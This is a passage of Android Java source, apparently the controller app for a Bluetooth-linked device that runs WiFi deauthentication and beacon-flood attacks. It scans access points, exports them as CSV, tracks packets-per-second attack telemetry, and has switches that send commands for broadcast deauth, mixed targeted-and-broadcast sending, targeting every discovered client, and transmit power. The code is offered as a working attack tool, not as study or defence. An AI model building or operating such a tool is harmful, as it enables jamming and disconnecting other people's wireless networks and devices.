                JSONArray arr = r.optJSONArray("aps");
                if (arr == null) {
                    ui.post(() -> toast(r.optString("err", "扫描失败")));
                    return;
                }
                List<Ap> list = new ArrayList<>();
                for (int i = 0; i < arr.length(); i++) {
                    JSONObject o = arr.getJSONObject(i);
                    Ap a = new Ap();
                    a.ssid = o.optString("ssid", "");
                    a.mac = o.optString("mac", "");
                    a.auth = o.optString("auth", "?");
                    a.ch = o.optInt("ch", 0);
                    a.rssi = o.optInt("rssi", -100);
                    list.add(a);
                }
                ui.post(() -> {
                    aps.clear();
                    aps.addAll(list);
                    renderAps();
                    log("扫描完成：" + list.size() + " 个 AP", cOk);
                    toast("发现 " + list.size() + " 个 WiFi");
                });
            } catch (Exception e) {
                ui.post(() -> toast("扫描失败：" + e.getMessage()));
            } finally {
                scanBusy = false;
                ui.post(() -> {
                    stopTimedProgress();
                    hideProgress();
                });
                ui.post(this::refresh);
            }
        });
    }

    private int bsExpected = 0;

    private void showProgress(boolean indeterminate, String label) {
        if (scanProgress == null) return;
        scanProgress.setVisibility(View.VISIBLE);
        scanProgress.setIndeterminate(indeterminate);
        if (!indeterminate) scanProgress.setProgress(0);
        if (scanProgressText != null) {
            scanProgressText.setVisibility(View.VISIBLE);
            scanProgressText.setText(label);
        }
    }

    private void updateProgress(int pct, String label) {
        if (scanProgress == null) return;
        scanProgress.setIndeterminate(false);
        scanProgress.setProgress(pct);
        if (scanProgressText != null) scanProgressText.setText(label);
    }

    private void hideProgress() {
        if (scanProgress != null) scanProgress.setVisibility(View.GONE);
        if (scanProgressText != null) scanProgressText.setVisibility(View.GONE);
    }

    /** Determinate bar driven by elapsed time (device has a fixed window). */
    private void startTimedProgress(long totalMs, String prefix) {
        stopTimedProgress();
        final long t0 = System.currentTimeMillis();
        progressTick = new Runnable() {
            @Override
            public void run() {
                if (!scanBusy) {
                    hideProgress();
                    return;
                }
                long el = System.currentTimeMillis() - t0;
                int pct = (int) Math.min(99, el * 100 / totalMs);
                updateProgress(pct, prefix + " " + pct + "%");
                ui.postDelayed(this, 200);
            }
        };
        ui.post(progressTick);
    }

    private void stopTimedProgress() {
        if (progressTick != null) {
            ui.removeCallbacks(progressTick);
            progressTick = null;
        }
    }

    /** Device pushes one "st" frame per second; no polling needed. */
    private void applyTelemetry(JSONObject o) {
        lastStateAt = System.currentTimeMillis();
        running = o.optInt("run", 0) == 1;
        mode = o.optString("md", "deauth");
        curCh = o.optInt("ch", 1);
        targetSet = o.optInt("ts", 0) == 1;
        target = o.optString("tg", "");
        watchOn = o.optInt("wt", 0) == 1;
        verTxt = "c5-app " + o.optString("vr", "?");

        long now = System.currentTimeMillis();
        long sn = o.optLong("sn", 0);
        if (lastT > 0 && sn >= lastSent) {
            double dt = (now - lastT) / 1000.0;
            if (dt > 0.4) {
                pps = Math.round((sn - lastSent) / dt);
                ppsEma = ppsEma <= 0 ? pps : ppsEma * 0.6 + pps * 0.4;
            }
        }
        lastSent = sn;
        lastT = now;
        sent = sn;
        txFail = o.optLong("fail", 0);
        if (running && !prevRunning) {
            sessionStart = now;
            sessionBase = sn;
            failBase = txFail;
            ppsEma = 0;
            ppsPeak = 0;
            ppsSum = 0;
            ppsN = 0;
        }
        if (running) {
            ppsPeak = Math.max(ppsPeak, pps);
            ppsSum += pps;
            ppsN++;
        }
        if (!running && prevRunning) {
            sessionEnd = now;
        }
        prevRunning = running;
        apOn = o.optInt("ap", 0) == 1;
        beaconOn = o.optInt("bcn", 0) == 1;
        beaconSsids = o.optInt("bcs", 0);
        beaconCh = o.optInt("bch", 0);
        beaconTotal = o.optLong("bct", 0);
        matchedClients = o.optInt("mat", 0);
        if (spark != null) spark.push(Math.round(ppsEma));

        double tp = o.optDouble("tp", Double.NaN);
        tempTxt = Double.isNaN(tp) ? "—" : String.format(Locale.US, "%.1f℃", tp);
        long up = o.optLong("up", 0);
        upTxt = up < 60 ? up + "s" : (up / 60) + "m" + (up % 60) + "s";
        long hp = o.optLong("hp", 0);
        long mh = o.optLong("mh", 0);
        heapTxt = (hp / 1024) + "K / " + (mh / 1024) + "K";
        int cli = o.optInt("cl", -1);
        cliTxt = cli < 0 ? "—" : String.valueOf(cli);
        int txp = o.optInt("tx", 80);
        txpTxt = (txp / 4) + " dBm";
        boolean guard = o.optInt("gd", 1) == 1;
        guardTxt = guard ? "开" : "关";
        bcast = o.optInt("bc", 0) == 1;
        if (bcastSwitch != null && bcastSwitch.isChecked() != bcast) {
            bcastSwitch.setOnCheckedChangeListener(null);
            bcastSwitch.setChecked(bcast);
            bcastSwitch.setOnCheckedChangeListener((v, checked) ->
                    cmd("bcast " + (checked ? "on" : "off"),
                            checked ? "广播模式已开启" : "广播模式已关闭"));
        }
        mix = o.optInt("mx", 1) == 1;
        if (mixSwitch != null && mixSwitch.isChecked() != mix) {
            mixSwitch.setOnCheckedChangeListener(null);
            mixSwitch.setChecked(mix);
            mixSwitch.setOnCheckedChangeListener((v, checked) ->
                    cmd("mix " + (checked ? "on" : "off"),
                            checked ? "定向+广播同发" : "仅发送单一模式"));
        }
        allSta = o.optInt("as", 1) == 1;
        if (allStaSwitch != null && allStaSwitch.isChecked() != allSta) {
            allStaSwitch.setOnCheckedChangeListener(null);
            allStaSwitch.setChecked(allSta);
            allStaSwitch.setOnCheckedChangeListener((v, checked) ->
                    cmd("allsta " + (checked ? "on" : "off"),
                            checked ? "将定向每个已发现客户端" : "仅按广播/单目标发送"));
        }
        boolean dt = o.optInt("dt", 0) == 1;
        if (detectSwitch != null && detectSwitch.isChecked() != dt) {
            detectSwitch.setOnCheckedChangeListener(null);
            detectSwitch.setChecked(dt);
            detectSwitch.setOnCheckedChangeListener((v, checked) ->
                    cmd("detect " + (checked ? "on" : "off"),
                            checked ? "检测已开启" : "检测已关闭"));
        }
        if (txpBar != null && !txpBar.isPressed()) txpBar.setProgress(txp);
        if (guardSwitch != null && guardSwitch.isChecked() != guard) {
            guardSwitch.setOnCheckedChangeListener(null);
            guardSwitch.setChecked(guard);
            guardSwitch.setOnCheckedChangeListener((v, checked) ->
                    cmd("guard " + (checked ? "on" : "off"), checked ? "守护已开启" : "守护已关闭"));
        }
        render();
    }

    private void refresh() {
        if (!connected) return;
        io.execute(() -> {
            try {
                req("ping", 2000);   // telemetry arrives on its own within 1s
            } catch (Exception ignored) {}
        });
    }

    private long lastStateLog = 0;
    private long lastStateAt = 0;

    private void applyState(JSONObject s) {
        lastStateAt = System.currentTimeMillis();
        running = s.optInt("running", 0) == 1;
        mode = s.optString("mode", "deauth");
        curCh = s.optInt("ch", 1);
        target = s.optString("target", "");
        targetSet = s.optInt("tset", 0) == 1;
        watchOn = s.optInt("watch", 0) == 1;
        verTxt = s.optString("ver", "—");
        int txp = s.optInt("txp", 80);
        txpTxt = (txp / 4) + " dBm";
        guardTxt = s.optInt("guard", 1) == 1 ? "开" : "关";

        long now = System.currentTimeMillis();
        long sn = s.optLong("sent", 0);
        if (lastT > 0 && sn >= lastSent) {
            double dt = (now - lastT) / 1000.0;
            if (dt > 0.5) pps = Math.round((sn - lastSent) / dt);
        }
        lastSent = sn;
        lastT = now;
        sent = sn;
        if (spark != null) spark.push(Math.round(ppsEma));

        double t = s.optDouble("temp", Double.NaN);
        tempTxt = Double.isNaN(t) ? "—" : String.format(Locale.US, "%.1f℃", t);
        long up = s.optLong("up", 0);
        upTxt = up < 60 ? up + "s" : (up / 60) + "m" + (up % 60) + "s";
        heapTxt = (s.optLong("heap", 0) / 1024) + "K";
        int cli = s.optInt("clients", -1);
        cliTxt = cli < 0 ? "—" : String.valueOf(cli);

        bssids.clear();
        JSONArray bs = s.optJSONArray("bssids");
        if (bs != null) {
            for (int i = 0; i < bs.length(); i++) {
                try {
                    JSONObject o = bs.getJSONObject(i);
                    bssids.add(new String[]{o.optString("mac"), String.valueOf(o.optInt("ch"))});
                } catch (Exception ignored) {}
            }
        }
        if (txpBar != null && !txpBar.isPressed()) txpBar.setProgress(txp);
        if (guardSwitch != null) guardSwitch.setChecked(s.optInt("guard", 1) == 1);
        render();
    }

    // ================================================================ log / export

    private void log(String msg, int color) {
        logEntries.add(new Object[]{msg, color});
        if (logEntries.size() > 300) logEntries.remove(0);
        renderLog();
    }

    private final List<Object[]> logEntries = new ArrayList<>();

    private void renderLog() {
        if (tvLog == null) return;
        SpannableStringBuilder all = new SpannableStringBuilder();
        String ts = String.format(Locale.US, "%tH:%tM:%tS ",
                System.currentTimeMillis(), System.currentTimeMillis(), System.currentTimeMillis());
        for (Object[] e : logEntries) {
            int color = (Integer) e[1];
            int lv = color == cDanger ? 2 : color == cWarn ? 1 : 0;
            if (logFilter != 0 && lv != logFilter) continue;
            int start = all.length();
            all.append(ts).append((String) e[0]).append("\n");
            all.setSpan(new ForegroundColorSpan(cDim), start, start + ts.length(),
                    Spanned.SPAN_EXCLUSIVE_EXCLUSIVE);
            all.setSpan(new ForegroundColorSpan(color), start + ts.length(), all.length(),
                    Spanned.SPAN_EXCLUSIVE_EXCLUSIVE);
        }
        tvLog.setText(all);
        if (tvLog.getParent() instanceof ScrollView) {
            ((ScrollView) tvLog.getParent()).post(() ->
                    ((ScrollView) tvLog.getParent()).fullScroll(View.FOCUS_DOWN));
        }
    }

    private void copyLog() {
        ClipboardManager cm = (ClipboardManager) getSystemService(Context.CLIPBOARD_SERVICE);
        cm.setPrimaryClip(ClipData.newPlainText("log", tvLog.getText().toString()));
        toast("日志已复制");
    }

    private void exportCsv() {
        if (aps.isEmpty()) { toast("还没有扫描结果"); return; }
        StringBuilder sb = new StringBuilder("ssid,bssid,channel,rssi,auth\n");
        for (Ap a : aps) {
            sb.append('"').append(a.ssid == null ? "" : a.ssid.replace("\"", "\"\"")).append("\",")
                    .append(a.mac).append(',').append(a.ch).append(',')
                    .append(a.rssi).append(',').append(a.auth).append('\n');
        }
        Intent i = new Intent(Intent.ACTION_SEND);
        i.setType("text/csv");
        i.putExtra(Intent.EXTRA_SUBJECT, "c5-scan.csv");
        i.putExtra(Intent.EXTRA_TEXT, sb.toString());
        startActivity(Intent.createChooser(i, "导出扫描结果"));
    }

    private void confirmReboot() {
        new AlertDialog.Builder(this)
                .setTitle("重启设备")
                .setMessage("设备会断开蓝牙并重启，稍后需要重新连接。")
                .setPositiveButton("重启", (d, w) -> {
                    io.execute(() -> {
                        try { req("reboot", 3000); } catch (Exception ignored) {}
                    });
                    toast("设备重启中…");
                })
                .setNegativeButton("取消", null)
                .show();
    }

    private void toast(String m) {
        Toast.makeText(this, m, Toast.LENGTH_SHORT).show();
        log(m, cDim);
    }

    // ================================================================ poll

    private final Runnable poller = new Runnable() {
        @Override public void run() {
            if (connected) refresh();
            ui.postDelayed(this, 2000);
        }
    };

    @Override
    protected void onResume() {
        super.onResume();
        ui.removeCallbacks(poller);   // telemetry is push-based; no polling
    }

    @Override
    protected void onPause() {
        super.onPause();
        ui.removeCallbacks(poller);
    }

    @Override
    protected void onDestroy() {
        super.onDestroy();
        stopKeepAlive();
        stopTimedProgress();
        stopScan();
        try { if (gatt != null) { gatt.disconnect(); gatt.close(); } } catch (Exception ignored) {}
        io.shutdownNow();
    }
}
